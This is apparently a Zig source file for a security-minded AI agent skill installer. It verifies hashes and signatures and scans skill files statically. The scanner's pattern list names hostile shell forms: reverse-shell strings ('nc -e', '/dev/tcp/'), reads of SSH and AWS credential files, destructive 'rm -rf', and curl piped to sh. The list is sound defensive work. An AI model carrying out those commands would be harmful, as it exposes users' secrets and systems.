//! Verified AI agent skill manager (`zap skill`).
//! Downloads SHA-256-pinned skills from a curated mirror (default: Luxion-AI/zap-skills,
//! verified in CI with NVIDIA SkillSpector) or local directories, stages atomically with
//! .bak rollback, runs static + optional `skillspector` scans, and symlinks into agent dirs.

const std = @import("std");
const Allocator = std.mem.Allocator;
const Io = std.Io;
const Dir = Io.Dir;
const mem = std.mem;
const c = @import("c");

const AppImage = @import("AppImage.zig");
const AurIndex = @import("AurIndex.zig");
const Config = @import("Config.zig");
const Desktop = @import("AppImage/Desktop.zig");
const Snapshot = @import("Pacman/Snapshot.zig");
const http = @import("http.zig");
const ui = @import("ui.zig");

pub const default_index_url = "https://raw.githubusercontent.com/Luxion-AI/zap-skills/main/index.json";
pub const index_cache_filename = "skills-index.json";
pub const index_etag_filename = "skills-index.etag";
pub const index_seq_filename = "skills-index.seq";
pub const registry_filename = "skills.json";

pub const Capabilities = struct {
    shell: bool = false,
    network: bool = false,
    filesystem_write: bool = false,
    read_only: bool = false,
};

pub const IndexSkill = struct {
    id: []const u8,
    name: []const u8 = "",
    version: []const u8 = "1.0.0",
    description: []const u8 = "",
    archive_url: []const u8,
    sha256: []const u8,
    size_bytes: u64 = 0,
    source: []const u8 = "",
    scan_status: []const u8 = "unknown",
    scanner: []const u8 = "",
    capabilities: Capabilities = .{},

    pub fn deinit(self: *IndexSkill, allocator: Allocator) void {
        allocator.free(self.id);
        if (self.name.len > 0) allocator.free(self.name);
        if (self.version.len > 0) allocator.free(self.version);
        if (self.description.len > 0) allocator.free(self.description);
        allocator.free(self.archive_url);
        allocator.free(self.sha256);
        if (self.source.len > 0) allocator.free(self.source);
        if (self.scan_status.len > 0) allocator.free(self.scan_status);
        if (self.scanner.len > 0) allocator.free(self.scanner);
        self.* = undefined;
    }
};

pub const RegistryEntry = struct {
    id: []const u8,
    version: []const u8,
    description: []const u8 = "",
    source: []const u8,
    sha256: []const u8,
    scan_status: []const u8 = "local",
    skill_dir: []const u8,
    backup_dir: []const u8 = "",
    prev_version: []const u8 = "",
    prev_sha256: []const u8 = "",
    symlinks: []const []const u8 = &.{},
    installed_at: i64 = 0,

    pub fn deinit(self: *RegistryEntry, allocator: Allocator) void {
        allocator.free(self.id);
        allocator.free(self.version);
        if (self.description.len > 0) allocator.free(self.description);
        allocator.free(self.source);
        allocator.free(self.sha256);
        if (self.scan_status.len > 0) allocator.free(self.scan_status);
        allocator.free(self.skill_dir);
        if (self.backup_dir.len > 0) allocator.free(self.backup_dir);
        if (self.prev_version.len > 0) allocator.free(self.prev_version);
        if (self.prev_sha256.len > 0) allocator.free(self.prev_sha256);
        for (self.symlinks) |s| allocator.free(s);
        if (self.symlinks.len > 0) allocator.free(self.symlinks);
        self.* = undefined;
    }
};

pub const Finding = struct {
    rel_path: []const u8,
    line_no: usize,
    rule: []const u8,

    pub fn deinit(self: *Finding, allocator: Allocator) void {
        allocator.free(self.rel_path);
        self.* = undefined;
    }
};

pub fn isSafeSkillId(id: []const u8) bool {
    if (id.len == 0 or id.len > 64) return false;
    if (!std.ascii.isLower(id[0]) and !std.ascii.isDigit(id[0])) return false;
    for (id) |ch| {
        const ok = std.ascii.isLower(ch) or std.ascii.isDigit(ch) or ch == '-' or ch == '_';
        if (!ok) return false;
    }
    return true;
}

pub fn isHex64(s: []const u8) bool {
    if (s.len != 64) return false;
    for (s) |ch| {
        if (!std.ascii.isHex(ch)) return false;
    }
    return true;
}

fn indexUrl(cfg: *const Config) []const u8 {
    if (cfg.skill_index_url) |u| {
        if (u.len > 0) return u;
    }
    return default_index_url;
}

fn skillsStoreRoot(allocator: Allocator, cfg: *const Config) ![]u8 {
    return try Dir.path.join(allocator, &.{ cfg.data_dir, "skills" });
}

fn dupeOpt(allocator: Allocator, s: []const u8) Allocator.Error![]const u8 {
    if (s.len == 0) return "";
    return try allocator.dupe(u8, s);
}

fn containsLower(haystack: []const u8, needle: []const u8) bool {
    if (needle.len > haystack.len) return false;
    var i: usize = 0;
    const end = haystack.len - needle.len + 1;
    outer: while (i < end) : (i += 1) {
        for (needle, 0..) |ch, j| {
            if (std.ascii.toLower(haystack[i + j]) != ch) continue :outer;
        }
        return true;
    }
    return false;
}

fn hasInPath(allocator: Allocator, io: Io, environ_map: *const std.process.Environ.Map, cmd: []const u8) bool {
    const path_env = environ_map.get("PATH") orelse return false;
    var it = mem.splitScalar(u8, path_env, ':');
    while (it.next()) |d| {
        if (d.len == 0) continue;
        const cand = Dir.path.join(allocator, &.{ d, cmd }) catch continue;
        defer allocator.free(cand);
        if (Dir.accessAbsolute(io, cand, .{})) |_| return true else |_| {}
    }
    return false;
}

/// Pure-Zig static safety scanner for SKILL.md and bundled scripts (fast pre-flight check).
pub fn scanDirStatic(allocator: Allocator, io: Io, root_path: []const u8) ![]Finding {
    var findings: std.ArrayList(Finding) = .empty;
    errdefer {
        for (findings.items) |*f| f.deinit(allocator);
        findings.deinit(allocator);
    }

    var dir = try Dir.openDirAbsolute(io, root_path, .{ .iterate = true });
    defer dir.close(io);
    var walker = try dir.walkSelectively(allocator);
    defer walker.deinit();

    const patterns = [_]struct { needle: []const u8, rule: []const u8 }{
        .{ .needle = "rm -rf /", .rule = "destructive root delete" },
        .{ .needle = "rm -rf ~", .rule = "destructive home delete" },
        .{ .needle = "~/.ssh", .rule = "SSH directory reference" },
        .{ .needle = ".ssh/id_", .rule = "SSH private key reference" },
        .{ .needle = "~/.aws/credentials", .rule = "AWS credentials reference" },
        .{ .needle = "/etc/shadow", .rule = "shadow password file access" },
        .{ .needle = "base64 -d", .rule = "obfuscated base64 decode" },
        .{ .needle = "base64 --decode", .rule = "obfuscated base64 decode" },
        .{ .needle = "eval $(", .rule = "dynamic shell eval" },
        .{ .needle = "chmod +s", .rule = "setuid bit modification" },
        .{ .needle = "nc -e", .rule = "reverse shell pattern" },
        .{ .needle = "/dev/tcp/", .rule = "raw TCP socket redirect" },
    };

    while (try walker.next(io)) |entry| {
        if (entry.kind == .directory) {
            if (!mem.startsWith(u8, entry.basename, ".")) try walker.enter(io, entry);
            continue;
        }
        if (entry.kind != .file) continue;
        const data = dir.readFileAlloc(io, entry.path, allocator, .limited(512 * 1024)) catch continue;
        defer allocator.free(data);

        var line_no: usize = 0;
        var lines = mem.splitScalar(u8, data, '\n');
        while (lines.next()) |line| {
            line_no += 1;
            const has_pipe_sh = (containsLower(line, "curl ") or containsLower(line, "wget ")) and
                (containsLower(line, "| sh") or containsLower(line, "|sh") or containsLower(line, "| bash") or containsLower(line, "|bash"));
            if (has_pipe_sh) {
                try findings.append(allocator, .{
                    .rel_path = try allocator.dupe(u8, entry.path),
                    .line_no = line_no,
                    .rule = "remote script pipe to shell",
                });
            }
            if (hasHiddenUnicode(line)) {
                try findings.append(allocator, .{
                    .rel_path = try allocator.dupe(u8, entry.path),
                    .line_no = line_no,
                    .rule = "hidden Unicode / bidi / tag injection char",
                });
            }
            for (patterns) |pat| {
                if (containsLower(line, pat.needle)) {
                    try findings.append(allocator, .{
                        .rel_path = try allocator.dupe(u8, entry.path),
                        .line_no = line_no,
                        .rule = pat.rule,
                    });
                }
            }
        }
    }
    return try findings.toOwnedSlice(allocator);
}

fn loadRegistry(allocator: Allocator, io: Io, data_dir: []const u8) !std.ArrayList(RegistryEntry) {
    var list: std.ArrayList(RegistryEntry) = .empty;
    errdefer {
        for (list.items) |*e| e.deinit(allocator);
        list.deinit(allocator);
    }
    const path = try Dir.path.join(allocator, &.{ data_dir, registry_filename });
    defer allocator.free(path);
    const bytes = Dir.cwd().readFileAlloc(io, path, allocator, .limited(4 * 1024 * 1024)) catch return list;
    defer allocator.free(bytes);
    if (bytes.len == 0) return list;

    const JsonEntry = struct {
        id: []const u8,
        version: []const u8 = "1.0.0",
        description: []const u8 = "",
        source: []const u8 = "",
        sha256: []const u8 = "",
        scan_status: []const u8 = "local",
        skill_dir: []const u8,
        backup_dir: []const u8 = "",
        prev_version: []const u8 = "",
        prev_sha256: []const u8 = "",
        symlinks: []const []const u8 = &.{},
        installed_at: i64 = 0,
    };
    const parsed = try std.json.parseFromSlice([]JsonEntry, allocator, bytes, .{ .ignore_unknown_fields = true });
    defer parsed.deinit();

    for (parsed.value) |je| {
        if (!isSafeSkillId(je.id)) continue;
        var syms = try allocator.alloc([]const u8, je.symlinks.len);
        for (je.symlinks, 0..) |s, i| syms[i] = try allocator.dupe(u8, s);
        try list.append(allocator, .{
            .id = try allocator.dupe(u8, je.id),
            .version = try allocator.dupe(u8, je.version),
            .description = try dupeOpt(allocator, je.description),
            .source = try allocator.dupe(u8, je.source),
            .sha256 = try allocator.dupe(u8, je.sha256),
            .scan_status = try dupeOpt(allocator, je.scan_status),
            .skill_dir = try allocator.dupe(u8, je.skill_dir),
            .backup_dir = try dupeOpt(allocator, je.backup_dir),
            .prev_version = try dupeOpt(allocator, je.prev_version),
            .prev_sha256 = try dupeOpt(allocator, je.prev_sha256),
            .symlinks = syms,
            .installed_at = je.installed_at,
        });
    }
    return list;
}

fn saveRegistry(allocator: Allocator, io: Io, data_dir: []const u8, entries: []const RegistryEntry) !void {
    try Dir.cwd().createDirPath(io, data_dir);
    const path = try Dir.path.join(allocator, &.{ data_dir, registry_filename });
    defer allocator.free(path);
    const tmp_path = try AppImage.uniqueTmpPath(allocator, data_dir, "skills-reg");
    defer allocator.free(tmp_path);

    var out: Io.Writer.Allocating = .init(allocator);
    defer out.deinit();
    try std.json.Stringify.value(entries, .{ .whitespace = .indent_2 }, &out.writer);
    try out.writer.writeByte('\n');
    {
        var f = try Dir.createFileAbsolute(io, tmp_path, .{});
        defer f.close(io);
        try f.writeStreamingAll(io, out.written());
    }
    try Dir.renameAbsolute(tmp_path, path, io);
}

fn findRegIndex(entries: []const RegistryEntry, id: []const u8) ?usize {
    for (entries, 0..) |e, i| {
        if (mem.eql(u8, e.id, id)) return i;
    }
    return null;
}

fn hasHiddenUnicode(line: []const u8) bool {
    var view = std.unicode.Utf8View.init(line) catch return false;
    var it = view.iterator();
    while (it.nextCodepoint()) |cp| {
        if ((cp >= 0x200B and cp <= 0x200F) or
            (cp >= 0x202A and cp <= 0x202E) or
            (cp >= 0x2060 and cp <= 0x2069) or
            cp == 0xFEFF or
            (cp >= 0xE0000 and cp <= 0xE007F)) return true;
    }
    return false;
}

fn loadSequence(allocator: Allocator, io: Io, cache_dir: []const u8) u64 {
    const p = Dir.path.join(allocator, &.{ cache_dir, index_seq_filename }) catch return 0;
    defer allocator.free(p);
    const raw = Dir.cwd().readFileAlloc(io, p, allocator, .limited(64)) catch return 0;
    defer allocator.free(raw);
    return std.fmt.parseInt(u64, mem.trim(u8, raw, " \t\r\n"), 10) catch 0;
}

fn saveSequence(allocator: Allocator, io: Io, cache_dir: []const u8, seq: u64) void {
    const p = Dir.path.join(allocator, &.{ cache_dir, index_seq_filename }) catch return;
    defer allocator.free(p);
    var buf: [32]u8 = undefined;
    const line = std.fmt.bufPrint(&buf, "{d}\n", .{seq}) catch return;
    if (Dir.createFileAbsolute(io, p, .{})) |f_val| {
        var f = f_val;
        f.writeStreamingAll(io, line) catch {};
        f.close(io);
    } else |_| {}
}

pub fn parseIndexSequence(allocator: Allocator, bytes: []const u8) u64 {
    const SeqOnly = struct { sequence: u64 = 0 };
    const parsed = std.json.parseFromSlice(SeqOnly, allocator, bytes, .{ .ignore_unknown_fields = true }) catch return 0;
    defer parsed.deinit();
    return parsed.value.sequence;
}

fn verifyPerFileHashesFromIndex(
    allocator: Allocator,
    io: Io,
    cache_dir: []const u8,
    skill_id: []const u8,
    stage_dir: []const u8,
) !void {
    const cache_path = try Dir.path.join(allocator, &.{ cache_dir, index_cache_filename });
    defer allocator.free(cache_path);
    const bytes = Dir.cwd().readFileAlloc(io, cache_path, allocator, .limited(4 * 1024 * 1024)) catch return;
    defer allocator.free(bytes);

    var parsed = std.json.parseFromSlice(std.json.Value, allocator, bytes, .{}) catch return;
    defer parsed.deinit();
    const root_obj = switch (parsed.value) {
        .object => |o| o,
        else => return,
    };
    const skills_val = root_obj.get("skills") orelse return;
    const skills_arr = switch (skills_val) {
        .array => |a| a,
        else => return,
    };
    var files_map: ?std.json.ObjectMap = null;
    for (skills_arr.items) |item| {
        const obj = switch (item) {
            .object => |o| o,
            else => continue,
        };
        const id_v = obj.get("id") orelse continue;
        if (id_v != .string or !mem.eql(u8, id_v.string, skill_id)) continue;
        if (obj.get("files")) |fv| {
            if (fv == .object) files_map = fv.object;
        }
        break;
    }
    const fm = files_map orelse return; // schema v1 compatibility

    var sdir = try Dir.openDirAbsolute(io, stage_dir, .{ .iterate = true });
    defer sdir.close(io);
    var walker = try sdir.walkSelectively(allocator);
    defer walker.deinit();
    var seen_count: usize = 0;
    while (try walker.next(io)) |entry| {
        if (entry.kind == .sym_link) return error.SymlinkForbidden;
        if (entry.kind == .directory) {
            try walker.enter(io, entry);
            continue;
        }
        if (entry.kind != .file) continue;
        const exp_val = fm.get(entry.path) orelse return error.UnlistedSkillFile;
        if (exp_val != .string or !isHex64(exp_val.string)) return error.InvalidChecksum;
        const full = try Dir.path.join(allocator, &.{ stage_dir, entry.path });
        defer allocator.free(full);
        const got = try AppImage.sha256FileHex(allocator, io, full);
        defer allocator.free(got);
        if (!std.ascii.eqlIgnoreCase(got, exp_val.string)) return error.FileHashMismatch;
        seen_count += 1;
    }
    if (seen_count != fm.count()) return error.MissingSkillFile;
}

/// Pure-Zig Ed25519 detached signature verification (hex-encoded 64-byte sig & 32-byte pubkey).
pub fn verifyEd25519Hex(message: []const u8, sig_hex: []const u8, pubkey_hex: []const u8) bool {
    const sig_trim = mem.trim(u8, sig_hex, " \t\r\n");
    const pk_trim = mem.trim(u8, pubkey_hex, " \t\r\n");
    if (sig_trim.len != 128 or pk_trim.len != 64) return false;
    var sig_bytes: [std.crypto.sign.Ed25519.Signature.encoded_length]u8 = undefined;
    var pk_bytes: [std.crypto.sign.Ed25519.PublicKey.encoded_length]u8 = undefined;
    _ = std.fmt.hexToBytes(&sig_bytes, sig_trim) catch return false;
    _ = std.fmt.hexToBytes(&pk_bytes, pk_trim) catch return false;
    const sig = std.crypto.sign.Ed25519.Signature.fromBytes(sig_bytes);
    const pk = std.crypto.sign.Ed25519.PublicKey.fromBytes(pk_bytes) catch return false;
    sig.verify(message, pk) catch return false;
    return true;
}

/// Compact line-based diff shown when updating/reinstalling an existing SKILL.md.
fn printSkillDiff(old_bytes: []const u8, new_bytes: []const u8, pal: ui.Palette, stderr: *Io.Writer) void {
    if (mem.eql(u8, old_bytes, new_bytes)) {
        stderr.print("  {s}(SKILL.md unchanged){s}\n", .{ pal.dim, pal.reset }) catch {};
        return;
    }
    var old_it = mem.splitScalar(u8, old_bytes, '\n');
    var new_it = mem.splitScalar(u8, new_bytes, '\n');
    var line_no: usize = 0;
    var shown: usize = 0;
    while (shown < 40) {
        const oa = old_it.next();
        const nb = new_it.next();
        if (oa == null and nb == null) break;
        line_no += 1;
        if (oa != null and nb != null and mem.eql(u8, oa.?, nb.?)) continue;
        if (oa) |ol| {
            stderr.print("  {s}-{d:>3}: {s}{s}\n", .{ pal.red, line_no, ol, pal.reset }) catch {};
            shown += 1;
        }
        if (nb) |nl| {
            stderr.print("  {s}+{d:>3}: {s}{s}\n", .{ pal.green, line_no, nl, pal.reset }) catch {};
            shown += 1;
        }
    }
    if (shown >= 40) stderr.print("  {s}...(diff truncated)...{s}\n", .{ pal.dim, pal.reset }) catch {};
}

pub fn syncIndex(allocator: Allocator, io: Io, cfg: *const Config) !usize {
    const url = indexUrl(cfg);
    if (!mem.startsWith(u8, url, "https://")) return error.InsecureUrl;

    try Dir.cwd().createDirPath(io, cfg.cache_dir);
    const cache_path = try Dir.path.join(allocator, &.{ cfg.cache_dir, index_cache_filename });
    defer allocator.free(cache_path);
    const etag_path = try Dir.path.join(allocator, &.{ cfg.cache_dir, index_etag_filename });
    defer allocator.free(etag_path);

    const old_etag = Dir.cwd().readFileAlloc(io, etag_path, allocator, .limited(512)) catch null;
    defer if (old_etag) |e| allocator.free(e);
    const trimmed_etag: ?[]const u8 = if (old_etag) |e| blk: {
        const t = mem.trim(u8, e, " \t\r\n");
        break :blk if (t.len > 0) t else null;
    } else null;

    var resp = try http.get(allocator, url, .{
        .if_none_match = trimmed_etag,
        .timeout_secs = 20,
        .max_bytes = 4 * 1024 * 1024,
    });
    defer resp.deinit(allocator);

    if (resp.meta.status == 304) {
        const cached_bytes = try Dir.cwd().readFileAlloc(io, cache_path, allocator, .limited(4 * 1024 * 1024));
        defer allocator.free(cached_bytes);
        if (cfg.skill_public_key) |pk_hex| {
            if (pk_hex.len > 0) {
                const sig_url = try std.fmt.allocPrint(allocator, "{s}.sig", .{url});
                defer allocator.free(sig_url);
                var sig_resp = http.get(allocator, sig_url, .{ .timeout_secs = 15, .max_bytes = 4096 }) catch
                    return error.SignatureMissing;
                defer sig_resp.deinit(allocator);
                if (sig_resp.meta.status < 200 or sig_resp.meta.status >= 300) return error.SignatureMissing;
                if (!verifyEd25519Hex(cached_bytes, sig_resp.body, pk_hex)) return error.InvalidSignature;
            }
        } else if (cfg.require_skill_sig) {
            return error.PublicKeyNotConfigured;
        }
        const cached = try parseIndexJson(allocator, cached_bytes);
        defer {
            for (cached) |*s| s.deinit(allocator);
            allocator.free(cached);
        }
        return cached.len;
    }
    if (resp.meta.status < 200 or resp.meta.status >= 300) return error.HttpErrorStatus;

    // Validate JSON before atomically replacing cache.
    const parsed = try parseIndexJson(allocator, resp.body);
    defer {
        for (parsed) |*s| s.deinit(allocator);
        allocator.free(parsed);
    }

    // Optional / required Ed25519 signature verification over exact index.json bytes.
    if (cfg.skill_public_key) |pk_hex| {
        if (pk_hex.len > 0) {
            const sig_url = try std.fmt.allocPrint(allocator, "{s}.sig", .{url});
            defer allocator.free(sig_url);
            var sig_resp = http.get(allocator, sig_url, .{ .timeout_secs = 15, .max_bytes = 4096 }) catch
                return error.SignatureMissing;
            defer sig_resp.deinit(allocator);
            if (sig_resp.meta.status < 200 or sig_resp.meta.status >= 300) return error.SignatureMissing;
            if (!verifyEd25519Hex(resp.body, sig_resp.body, pk_hex)) return error.InvalidSignature;
        }
    } else if (cfg.require_skill_sig) {
        return error.PublicKeyNotConfigured;
    }

    const new_seq = parseIndexSequence(allocator, resp.body);
    const old_seq = loadSequence(allocator, io, cfg.cache_dir);
    if (new_seq > 0 and old_seq > 0 and new_seq < old_seq) {
        return error.IndexRollbackDetected;
    }

    const tmp_path = try AppImage.uniqueTmpPath(allocator, cfg.cache_dir, "skills-idx");
    defer {
        Dir.deleteFileAbsolute(io, tmp_path) catch {};
        allocator.free(tmp_path);
    }
    {
        var f = try Dir.createFileAbsolute(io, tmp_path, .{});
        defer f.close(io);
        try f.writeStreamingAll(io, resp.body);
    }
    try Dir.renameAbsolute(tmp_path, cache_path, io);
    if (new_seq > old_seq) saveSequence(allocator, io, cfg.cache_dir, new_seq);

    if (resp.meta.etag.len > 0) {
        const etag_tmp = AppImage.uniqueTmpPath(allocator, cfg.cache_dir, "skills-etag") catch null;
        defer if (etag_tmp) |et| {
            Dir.deleteFileAbsolute(io, et) catch {};
            allocator.free(et);
        };
        if (etag_tmp) |et| {
            if (Dir.createFileAbsolute(io, et, .{})) |ef_val| {
                var ef = ef_val;
                const ok = if (ef.writeStreamingAll(io, resp.meta.etag)) true else |_| false;
                ef.close(io);
                if (ok) Dir.renameAbsolute(et, etag_path, io) catch {};
            } else |_| {}
        }
    }
    return parsed.len;
}

pub fn parseIndexJson(allocator: Allocator, bytes: []const u8) ![]IndexSkill {
    const JsonSkill = struct {
        id: []const u8,
        name: []const u8 = "",
        version: []const u8 = "1.0.0",
        description: []const u8 = "",
        archive_url: []const u8,
        sha256: []const u8,
        size_bytes: u64 = 0,
        source: []const u8 = "",
        scan_status: []const u8 = "unknown",
        scanner: []const u8 = "",
        capabilities: Capabilities = .{},
    };
    const JsonIndex = struct {
        schema: u32 = 1,
        sequence: u64 = 0,
        skills: []JsonSkill = &.{},
    };
    const parsed = try std.json.parseFromSlice(JsonIndex, allocator, bytes, .{ .ignore_unknown_fields = true });
    defer parsed.deinit();

    var out: std.ArrayList(IndexSkill) = .empty;
    errdefer {
        for (out.items) |*s| s.deinit(allocator);
        out.deinit(allocator);
    }
    for (parsed.value.skills) |js| {
        if (!isSafeSkillId(js.id)) continue;
        if (!mem.startsWith(u8, js.archive_url, "https://")) continue;
        if (!isHex64(js.sha256)) continue;
        try out.append(allocator, .{
            .id = try allocator.dupe(u8, js.id),
            .name = try dupeOpt(allocator, js.name),
            .version = try dupeOpt(allocator, js.version),
            .description = try dupeOpt(allocator, js.description),
            .archive_url = try allocator.dupe(u8, js.archive_url),
            .sha256 = try allocator.dupe(u8, js.sha256),
            .size_bytes = js.size_bytes,
            .source = try dupeOpt(allocator, js.source),
            .scan_status = try dupeOpt(allocator, js.scan_status),
            .scanner = try dupeOpt(allocator, js.scanner),
            .capabilities = js.capabilities,
        });
    }
    return try out.toOwnedSlice(allocator);
}

fn loadIndex(allocator: Allocator, io: Io, cache_dir: []const u8) ![]IndexSkill {
    const cache_path = try Dir.path.join(allocator, &.{ cache_dir, index_cache_filename });
    defer allocator.free(cache_path);
    const bytes = try Dir.cwd().readFileAlloc(io, cache_path, allocator, .limited(4 * 1024 * 1024));
    defer allocator.free(bytes);
    return try parseIndexJson(allocator, bytes);
}

fn resolveTargetDirs(allocator: Allocator, io: Io, cfg: *const Config, spec_opt: ?[]const u8) !std.ArrayList([]const u8) {
    var dirs: std.ArrayList([]const u8) = .empty;
    errdefer {
        for (dirs.items) |d| allocator.free(d);
        dirs.deinit(allocator);
    }
    const spec = spec_opt orelse cfg.skill_targets orelse "auto";
    if (mem.eql(u8, spec, "auto")) {
        const candidates = [_][]const u8{ ".agents/skills", ".gemini/config/skills", ".config/opencode/skills" };
        for (candidates) |rel| {
            const full = try Dir.path.join(allocator, &.{ cfg.home, rel });
            if (Dir.accessAbsolute(io, full, .{})) |_| {
                try dirs.append(allocator, full);
            } else |_| {
                allocator.free(full);
            }
        }
        if (dirs.items.len == 0) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".agents/skills" }));
        }
        return dirs;
    }

    var it = mem.tokenizeAny(u8, spec, ", ");
    while (it.next()) |tok| {
        if (mem.eql(u8, tok, "all")) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".agents/skills" }));
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".gemini/config/skills" }));
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".config/opencode/skills" }));
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".claude/skills" }));
        } else if (mem.eql(u8, tok, "agents")) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".agents/skills" }));
        } else if (mem.eql(u8, tok, "gemini") or mem.eql(u8, tok, "antigravity")) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".gemini/config/skills" }));
        } else if (mem.eql(u8, tok, "opencode")) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".config/opencode/skills" }));
        } else if (mem.eql(u8, tok, "claude")) {
            try dirs.append(allocator, try Dir.path.join(allocator, &.{ cfg.home, ".claude/skills" }));
        } else {
            return error.InvalidSkillTarget;
        }
    }
    if (dirs.items.len == 0) return error.InvalidSkillTarget;
    return dirs;
}

const max_skill_uncompressed_bytes: u64 = 64 * 1024 * 1024;

fn validateSkillArchiveFile(allocator: Allocator, io: Io, tar_path: []const u8) !void {
    var f = try Dir.openFileAbsolute(io, tar_path, .{});
    defer f.close(io);
    var file_buf: [8192]u8 = undefined;
    var reader = f.reader(io, &file_buf);
    var gzip_buffer: [std.compress.flate.max_window_len]u8 = undefined;
    var decompress = std.compress.flate.Decompress.init(&reader.interface, .gzip, &gzip_buffer);

    var archive_root: ?[]const u8 = null;
    defer if (archive_root) |r| allocator.free(r);
    var seen: std.StringHashMapUnmanaged(void) = .empty;
    defer {
        var kit = seen.keyIterator();
        while (kit.next()) |k| allocator.free(k.*);
        seen.deinit(allocator);
    }
    var total_bytes: u64 = 0;
    var file_name_buffer: [Dir.max_path_bytes]u8 = undefined;
    var link_name_buffer: [Dir.max_path_bytes]u8 = undefined;
    var iterator: std.tar.Iterator = .init(&decompress.reader, .{
        .file_name_buffer = &file_name_buffer,
        .link_name_buffer = &link_name_buffer,
    });
    while (try iterator.next()) |entry| {
        if (entry.kind != .file and entry.kind != .directory) return error.UnsafeArchiveEntry;
        if (Dir.path.isAbsolute(entry.name)) return error.InvalidSnapshot;
        total_bytes = std.math.add(u64, total_bytes, entry.size) catch return error.ArchiveTooLarge;
        if (total_bytes > max_skill_uncompressed_bytes) return error.ArchiveTooLarge;
        const name = mem.trimEnd(u8, entry.name, "/");
        var comps = mem.splitScalar(u8, name, '/');
        while (comps.next()) |comp| {
            if (comp.len == 0 or mem.eql(u8, comp, ".") or mem.eql(u8, comp, "..")) {
                return error.InvalidSnapshot;
            }
        }
        const root_end = mem.indexOfScalar(u8, name, '/') orelse name.len;
        if (archive_root) |root| {
            if (!mem.eql(u8, root, name[0..root_end])) return error.InvalidSnapshot;
        } else {
            archive_root = try allocator.dupe(u8, name[0..root_end]);
        }
        if (seen.contains(name)) return error.InvalidSnapshot;
        try seen.put(allocator, try allocator.dupe(u8, name), {});
    }
    var trailing: [4096]u8 = undefined;
    while (true) {
        const n = try decompress.reader.readSliceShort(&trailing);
        if (n == 0) break;
        total_bytes = std.math.add(u64, total_bytes, n) catch return error.ArchiveTooLarge;
        if (total_bytes > max_skill_uncompressed_bytes) return error.ArchiveTooLarge;
    }
}

fn copyLocalSkillDir(allocator: Allocator, io: Io, src_root: []const u8, dst_root: []const u8) !void {
    try Dir.cwd().createDirPath(io, dst_root);
    var src = if (Dir.path.isAbsolute(src_root))
        try Dir.openDirAbsolute(io, src_root, .{ .iterate = true })
    else
        try Dir.cwd().openDir(io, src_root, .{ .iterate = true });
    defer src.close(io);

    var walker = try src.walkSelectively(allocator);
    defer walker.deinit();
    while (try walker.next(io)) |entry| {
        if (entry.kind == .sym_link) return error.SymlinkForbidden;
        if (entry.kind == .directory) {
            if (mem.startsWith(u8, entry.basename, ".")) continue;
            const sub_dst = try Dir.path.join(allocator, &.{ dst_root, entry.path });
            defer allocator.free(sub_dst);
            try Dir.cwd().createDirPath(io, sub_dst);
            try walker.enter(io, entry);
            continue;
        }
        if (entry.kind != .file) continue;
        if (mem.startsWith(u8, entry.basename, ".")) continue;
        const src_full = if (Dir.path.isAbsolute(src_root))
            try Dir.path.join(allocator, &.{ src_root, entry.path })
        else blk: {
            var pbuf: [Dir.max_path_bytes]u8 = undefined;
            const rp = pbuf[0..try src.realPath(io, &pbuf)];
            break :blk try Dir.path.join(allocator, &.{ rp, entry.path });
        };
        defer allocator.free(src_full);
        const dst_full = try Dir.path.join(allocator, &.{ dst_root, entry.path });
        defer allocator.free(dst_full);
        try AppImage.copyFileStreaming(io, src_full, dst_full);
    }
}

fn runExternalSkillspector(
    allocator: Allocator,
    io: Io,
    environ_map: *const std.process.Environ.Map,
    path: []const u8,
    stderr: *Io.Writer,
) ?bool {
    if (!hasInPath(allocator, io, environ_map, "skillspector")) return null;
    stderr.writeAll(":: Running NVIDIA SkillSpector (--no-llm)...\n") catch {};
    stderr.flush() catch {};
    const res = std.process.run(allocator, io, .{
        .argv = &.{ "skillspector", "scan", path, "--no-llm" },
        .environ_map = environ_map,
        .stdout_limit = .limited(256 * 1024),
        .stderr_limit = .limited(256 * 1024),
    }) catch return null;
    defer allocator.free(res.stdout);
    defer allocator.free(res.stderr);
    if (res.stdout.len > 0) stderr.writeAll(res.stdout) catch {};
    if (res.stderr.len > 0) stderr.writeAll(res.stderr) catch {};
    stderr.flush() catch {};
    return res.term == .exited and res.term.exited == 0;
}

fn parseSkillMdVersion(text: []const u8) []const u8 {
    if (!mem.startsWith(u8, text, "---\n")) return "local";
    const end = mem.indexOfPos(u8, text, 4, "\n---") orelse return "local";
    var lines = mem.splitScalar(u8, text[4..end], '\n');
    while (lines.next()) |raw| {
        const line = mem.trim(u8, raw, " \t\r");
        if (mem.startsWith(u8, line, "version:")) {
            const v = mem.trim(u8, line["version:".len..], " \t\"'");
            if (v.len > 0) return v;
        }
    }
    return "local";
}

fn isLocalDir(io: Io, path: []const u8) bool {
    var d = (if (Dir.path.isAbsolute(path))
        Dir.openDirAbsolute(io, path, .{})
    else
        Dir.cwd().openDir(io, path, .{})) catch return false;
    d.close(io);
    return true;
}

pub fn install(
    allocator: Allocator,
    io: Io,
    environ_map: *const std.process.Environ.Map,
    cfg: *const Config,
    source: []const u8,
    target_spec: ?[]const u8,
    skip_review: bool,
    noconfirm: bool,
    pal: ui.Palette,
    stderr: *Io.Writer,
) !void {
    const store_root = try skillsStoreRoot(allocator, cfg);
    defer allocator.free(store_root);
    try Dir.cwd().createDirPath(io, store_root);
    try Dir.cwd().createDirPath(io, cfg.cache_dir);

    var id_owned: []u8 = undefined;
    var version_owned: []u8 = undefined;
    var desc_owned: []u8 = "";
    var src_owned: []u8 = undefined;
    var scan_status_owned: []u8 = undefined;
    var sha_owned: []u8 = undefined;
    var caps: Capabilities = .{};
    var from_mirror = false;

    const stage_label = try AppImage.uniqueTmpPath(allocator, store_root, ".stage");
    defer {
        Dir.cwd().deleteTree(io, stage_label) catch {};
        allocator.free(stage_label);
    }
    try Dir.cwd().createDirPath(io, stage_label);

    if (isLocalDir(io, source)) {
        const base = Dir.path.basename(mem.trimEnd(u8, source, "/"));
        if (!isSafeSkillId(base)) return error.InvalidSkillId;
        try copyLocalSkillDir(allocator, io, source, stage_label);
